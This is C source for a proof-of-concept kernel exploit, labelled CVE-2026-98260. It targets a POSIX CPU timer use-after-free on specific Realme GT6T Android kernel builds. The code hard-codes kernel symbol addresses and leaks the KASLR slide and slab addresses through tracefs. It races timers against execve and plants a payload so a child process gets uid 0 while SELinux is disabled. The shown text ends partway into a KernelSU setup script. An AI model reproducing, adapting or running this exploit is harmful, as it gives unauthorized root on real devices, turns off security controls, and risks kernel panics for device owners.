/*
 * GT6T Timer PoC - CVE-2026-98260
 *
 * Copyright (c) 2026 YuKongA
 * Copyright (c) 2026 kpgc10kai
 * Copyright (c) 2026 BROxKEN
 * Copyright (c) 2026 zenrgit
 *
 * MIT License. See LICENSE / README.md.
 *
 * Upstream:
 *   https://github.com/YuKongA/CVE-2026-98260
 *   https://github.com/kpgc10kai
 */

/*
 * trigger - multi-profile CVE-2026-98260 (POSIX CPU timer UAF) exploit for
 *           supported Realme/OPPO kernels across the 6.1, 6.6 and 6.18
 *           generations.
 *
 * Profiles are selected from uname -r; device_match pins profiles that share
 * one GKI image. Complete profile table is g_profiles[] below.
 * KASLR is on and 2 MB-aligned.
 *
 * Endgames:
 *   default / shell / verify
 *     Zero write to child cred->uid.  Child setuid(0), execs sh.
 *   fake
 *     task->cred -> fake full-cap cred in the reclaimed page; SELinux
 *     disabled; worker forks, normalizes, loads ksud late-load.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3

/* ------------------------------------------------------------------ */
/* Profile definition                                                  */
/* ------------------------------------------------------------------ */
struct target_profile
{
    const char *name;
    /* Substring of `uname -r`; matched with strstr(). */
    const char *kernel_match;
    unsigned long page_size;
    unsigned int page_shift;
    unsigned int slab_order;
    unsigned long slab_size;
    unsigned long long static_timer_site;
    unsigned long long timer_site_low21;
    unsigned long long selinux_state_static;
    unsigned long long panic_on_warn_static;
    unsigned long long copy_process_low21;
    unsigned long long root_user_static;
    unsigned long long init_user_ns_static;
    unsigned long long init_ucounts_static;
    unsigned long long init_groups_static;
    unsigned long long linear_min;
    unsigned long long linear_max;
    /* task_alloc_site_low21: KASLR-immune task alloc call site.
     * task_alloc_bytes: fallback size only. */
    unsigned long long task_alloc_site_low21;
    unsigned long long task_alloc_bytes;
    /* Per-build layout and slab constants. */
    const char *kmi;
    unsigned long long timer_alloc;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned int cred_uid_off;
    unsigned long long off_task_cred;
    unsigned int selinux_cred_off;
    unsigned long long task_alloc_max;
    /* Optional device prefix pin against ro.product.device or ro.product.model.
     * NULL matches any device. */
    const char *device_match;
    /* Zero uses defaults: k_itimer.it 0x78, trace bytes_req/bytes_alloc +0x10/+0x18. */
    unsigned int k_itimer_it_off;
    unsigned int trace_req_off;
    unsigned int trace_alloc_off;
};

/* Common per-KMI layout and slab constants. */
#define LAYOUT_6_1 \
    "android14-6.1", 0x108ULL, 0xb0ULL, 0xc0ULL, 4U, 0x838ULL, 0U, 0x16c0ULL
#define LAYOUT_6_6 \
    "android15-6.6", 0x108ULL, 0xb8ULL, 0xc0ULL, 8U, 0x820ULL, 0U, 0x16c0ULL

/* Build 1200 - Linux 6.1.141-android14-11-o-gf61012bbfa24, 4K pages. */
static const struct target_profile profile_gt6t_1200 = {
    "gt6t-1200",
    "6.1.141-android14-11-o-gf61012bbfa24",
    4096UL, 12, 1, 8192UL,
    0xffffffc00843a428ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x03a428ULL,            /* timer_site_low21                        */
    0xffffffc00a269e60ULL,  /* selinux_state_static                    */
    0xffffffc00a01b2c8ULL,  /* panic_on_warn_static                    */
    0x1d023cULL,            /* copy_process_low21                      */
    0xffffffc00a040d40ULL,  /* root_user_static                        */
    0xffffffc00a040ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0425c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a042060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x01d039cULL,           /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fixed in this build)   */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                 */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT6T build 1310 - Linux 6.1.157-android14-11-o-g00d81d97d759.
 * Timer site do_timer_create+0xa8, k_itimer 0x108, task->cred 0x838, cred 0xb0.
 * Dynamic task_struct size: match the allocation call site. Pre-fix.
 */
static const struct target_profile profile_gt6t_1310 = {
    "gt6t-1310",
    "6.1.157-android14-11-o-g00d81d97d759",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa24ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa24ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e818ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x04e978ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

static const struct target_profile *g_tgt = &profile_gt6t_1310;
static char g_device[128] = "unknown";
static char g_kernel[256] = "unknown";

#define PAGE (g_tgt->page_size)
#define PAGE_SHIFT (g_tgt->page_shift)
#define SLAB_ORDER (g_tgt->slab_order)
#define SLAB_SIZE (g_tgt->slab_size)
#define SLAB_MASK (~(unsigned long long)(SLAB_SIZE - 1))
#define SLAB_OFF_MASK ((unsigned long long)(SLAB_SIZE - 1))
#define LINEAR_MIN (g_tgt->linear_min)
#define LINEAR_MAX (g_tgt->linear_max)
#define SOCKBUF SLAB_SIZE
#define STATIC_TIMER_SITE (g_tgt->static_timer_site)
#define TIMER_SITE_LOW21 (g_tgt->timer_site_low21)
#define SELINUX_STATE_STATIC (g_tgt->selinux_state_static)
#define PANIC_ON_WARN_STATIC (g_tgt->panic_on_warn_static)
#define COPY_PROCESS_LOW21 (g_tgt->copy_process_low21)
#define ROOT_USER_STATIC (g_tgt->root_user_static)
#define INIT_USER_NS_STATIC (g_tgt->init_user_ns_static)
#define INIT_UCOUNTS_STATIC (g_tgt->init_ucounts_static)
#define INIT_GROUPS_STATIC (g_tgt->init_groups_static)

#define KMI (g_tgt->kmi)
#define TIMER_ALLOC (g_tgt->timer_alloc)
#define CRED_REQ (g_tgt->cred_req)
#define CRED_ALLOC (g_tgt->cred_alloc)
#define CRED_UID_OFF (g_tgt->cred_uid_off)
#define OFF_TASK_CRED (g_tgt->off_task_cred)
#define SELINUX_CRED_OFF (g_tgt->selinux_cred_off)
/*
 * task_struct cache size. 6.1 and 6.6 build task_struct_cachep from
 * arch_task_struct_size, which vendors extend past the BTF size, so the
 * profile carries both the BTF size and the upper bound accepted from the
 * trace record. The call-site tag below is the primary matcher.
 */
#define TASK_ALLOC_BYTES (g_tgt->task_alloc_bytes)
#define TASK_ALLOC_MAX (g_tgt->task_alloc_max)
/*
 * Call-site tag for the task_struct allocation: [20:0] of the instruction
 * after `bl kmem_cache_alloc_node` inside copy_process (copy_process+0x160).
 * KASLR-immune and independent of the dynamic task_struct size.
 */
#define TASK_ALLOC_SITE_LOW21 (g_tgt->task_alloc_site_low21)
/* 6.18 uses k_itimer.it 0xe0 and trace offsets +0x18/+0x20. */
#define KITIMER_IT_OFF (g_tgt->k_itimer_it_off ? g_tgt->k_itimer_it_off : 0x78U)
#define TRACE_REQ_OFF (g_tgt->trace_req_off ? g_tgt->trace_req_off : 16U)
#define TRACE_ALLOC_OFF (g_tgt->trace_alloc_off ? g_tgt->trace_alloc_off : 24U)
#define FULLCAP 0x1ffffffffffULL
#define SELINUX_SID_KERNEL 1U
#define FAKE_CRED_OFF 0x18ULL

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide;
static int g_held;
static int g_fake_stage;
static int g_probe;
static int g_survey;
static unsigned long long g_child_task;
static unsigned g_t_page_alloc, g_t_page_free;

/*
 * Per-boot KASLR facts from FPS_KNOWN_BASE / FPS_KNOWN_SLIDE. The app only
 * supplies values keyed to the current boot_id after pair_base agreement.
 */
static int g_known_base;

static unsigned long long parse_ull_env(const char *name)
{
    const char *v = getenv(name);
    char *end = NULL;
    unsigned long long x;

    if (!v || !*v)
        return 0;
    errno = 0;
    x = strtoull(v, &end, 0);
    if (errno || end == v)
        return 0;
    return x;
}

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static int g_logfd = -1;

static void log_open(void)
{
    mkdir("/data/local/tmp/.rr", 0700);
    g_logfd = open("/data/local/tmp/.rr/timer.log",
                   O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0600);
}

static void logf(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (n <= 0)
        return;
    if (n > (int)sizeof(buf) - 1)
        n = (int)sizeof(buf) - 1;
    (void)write(STDOUT_FILENO, buf, (size_t)n);
    if (g_logfd >= 0)
        (void)write(g_logfd, buf, (size_t)n);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}

static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}

static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}

static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}

static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

static int pair_slab_pfn(const unsigned char *b, size_t n, int pid,
                         unsigned long long vslab,
                         unsigned long long *out_pfn)
{
    unsigned long long pend[64];
    int np = 0;

    for (size_t i = 8; i + TRACE_ALLOC_OFF + 8 <= n; i += 4)
    {
        if ((int)u32(b, i - 4) != pid)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_alloc)
        {
            unsigned long long pfn = u64(b, i);

            if (pfn < (1ULL << 26) && u32(b, i + 8) == SLAB_ORDER)
            {
                if (np == 64)
                    memmove(pend, pend + 1, 63 * sizeof(pend[0])), np--;
                pend[np++] = pfn;
            }
            continue;
        }
        if ((u64(b, i) & 0x1fffffULL) != TIMER_SITE_LOW21 ||
            u64(b, i + TRACE_REQ_OFF) != TIMER_ALLOC ||
            u64(b, i + TRACE_ALLOC_OFF) != TIMER_ALLOC)
            continue;
        {
            unsigned long long ptr = u64(b, i + 8);

            if (!is_kernel_ptr(ptr) || (ptr & SLAB_MASK) != vslab)
                continue;
            if (np > 0)
            {
                *out_pfn = pend[np - 1];
                return 1;
            }
            return 0;
        }
    }
    return 0;
}

static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + TRACE_ALLOC_OFF + 8 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & 0x1fffffULL) != TIMER_SITE_LOW21)
            continue;
        ptr = u64(b, i + 8);
        if (u64(b, i + TRACE_REQ_OFF) != TIMER_ALLOC ||
            u64(b, i + TRACE_ALLOC_OFF) != TIMER_ALLOC ||
            !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 8; i + TRACE_ALLOC_OFF + 8 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr) ||
            u64(b, i + TRACE_REQ_OFF) != CRED_REQ ||
            u64(b, i + TRACE_ALLOC_OFF) != CRED_ALLOC)
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int task_alloc_size(unsigned long long v)
{
    return v >= TASK_ALLOC_BYTES && v <= TASK_ALLOC_MAX;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + TRACE_ALLOC_OFF + 8 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        /* Verify allocation belongs to our targeted parent PID */
        if (u32(b, i - 4) != (unsigned)pid)
            continue;

        site = u64(b, i);
        ptr = u64(b, i + 8);
        req = u64(b, i + TRACE_REQ_OFF);
        alloc = u64(b, i + TRACE_ALLOC_OFF);

        if (!is_kernel_ptr(ptr))
            continue;

        /* Dynamic task_struct size: match the allocation call site first,
         * keeping the size range as a fallback. */
        if ((site & 0x1fffffULL) != TASK_ALLOC_SITE_LOW21 &&
            !task_alloc_size(req) && !task_alloc_size(alloc))
            continue;

        *out = ptr;
        found++;
    }
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != (int)SLAB_ORDER)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct page_pair *best = NULL;

        for (int k = 0; k < np; k++)
            if (pairs[k].alloc_type && pairs[k].free_type &&
                pairs[k].alloc_type != pairs[k].free_type &&
                (!best || pairs[k].hits > best->hits))
                best = &pairs[k];
        if (!best)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        g_t_page_alloc = best->alloc_type;
        g_t_page_free = best->free_type;
    }
    logf("[ids] page_alloc=%u page_free=%u pairs=%d\n",
         g_t_page_alloc, g_t_page_free, np);
    return 0;
}

struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & SLAB_MASK;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != (int)SLAB_ORDER ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << PAGE_SHIFT);
            unsigned h = (unsigned)((base >> PAGE_SHIFT) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    unsigned long long site0 = 0;
    int hc = 0, rn = 0, made = 0, me = getpid();
    long n;

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);

        for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
        {
            unsigned long long pfn = u64(raw, i);

            if (pfn >= (1ULL << 26) || (int)u32(raw, i + 8) != (int)SLAB_ORDER ||
                u32(raw, i - 4) != (unsigned)me ||
                (u32(raw, i - 8) & 0xffff) != g_t_page_alloc)
                continue;
            if (rn == 64)
                memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
            recent[rn++] = pfn;
        }
        for (int i = 0; i < c; i++)
        {
            unsigned long long slab = ptrs[i] & SLAB_MASK;

            for (int j = 0; j < rn; j++)
            {
                unsigned long long base = slab - (recent[j] << PAGE_SHIFT);
                int f = 0;

                for (int k = 0; k < hc; k++)
                    if (hist[k] == base)
                    {
                        hcnt[k]++;
                        f = 1;
                        break;
                    }
                if (!f && hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
            }
        }
    }
    {
        unsigned long long best = 0, bestc = 0;

        for (int k = 0; k < hc; k++)
            if (hcnt[k] > bestc)
            {
                bestc = hcnt[k];
                best = hist[k];
            }
        logf("[base] made=%d site=%#llx slide=%#llx best=%#llx count=%llu\n",
             made, site0, site0 ? site0 - STATIC_TIMER_SITE : 0, best, bestc);
        return bestc >= 4 ? best : 0;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go))
        sched_yield();
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}

static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)))
        sched_yield();
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&g_stop, 1);
    _exit(0);
}

static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
        _exit(117);
    if (read(g_ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && !g_probe &&
            timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&g_exec_tid, tid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    /* 0.2ms x 25000 = bounded 5s wait for the zombie. */
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 25000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void ignore_term_signals(void)
{
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
}

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    ignore_term_signals();
    fflush(stdout);
    for (;;)
        pause();
}

static void hold_forever(const char *why)
{
    logf("[!] %s -- parked; reboot to clean\n", why);
    ignore_term_signals();
    fflush(stdout);
    for (;;)
        pause();
}

static int slide_sane(unsigned long long slide)
{
    /* KASLR slide is a multiple of the 2MiB text alignment and
     * bounded well under the VA39 kernel span (real slides seen
     * up to ~0x284ac00000). A misaligned slide means the
     * assumed static block is wrong; refuse to derive addresses
     * from it instead of planting garbage into live kernel data. */
    if (!slide || (slide & 0x1fffffULL))
        return 0;
    if (slide >= 0x4000000000ULL)
        return 0;
    return 1;
}

static int build_payload(unsigned char *buf, size_t off,
                         unsigned long long parent, unsigned long long target)
{
    if (off + 0x18 > SOCKBUF)
        return -1;
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
    return 0;
}

static void write_ksu_script(void)
{
    static const char script_head[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
        "grep -E '^(Cap|Seccomp)' /proc/self/status\n"
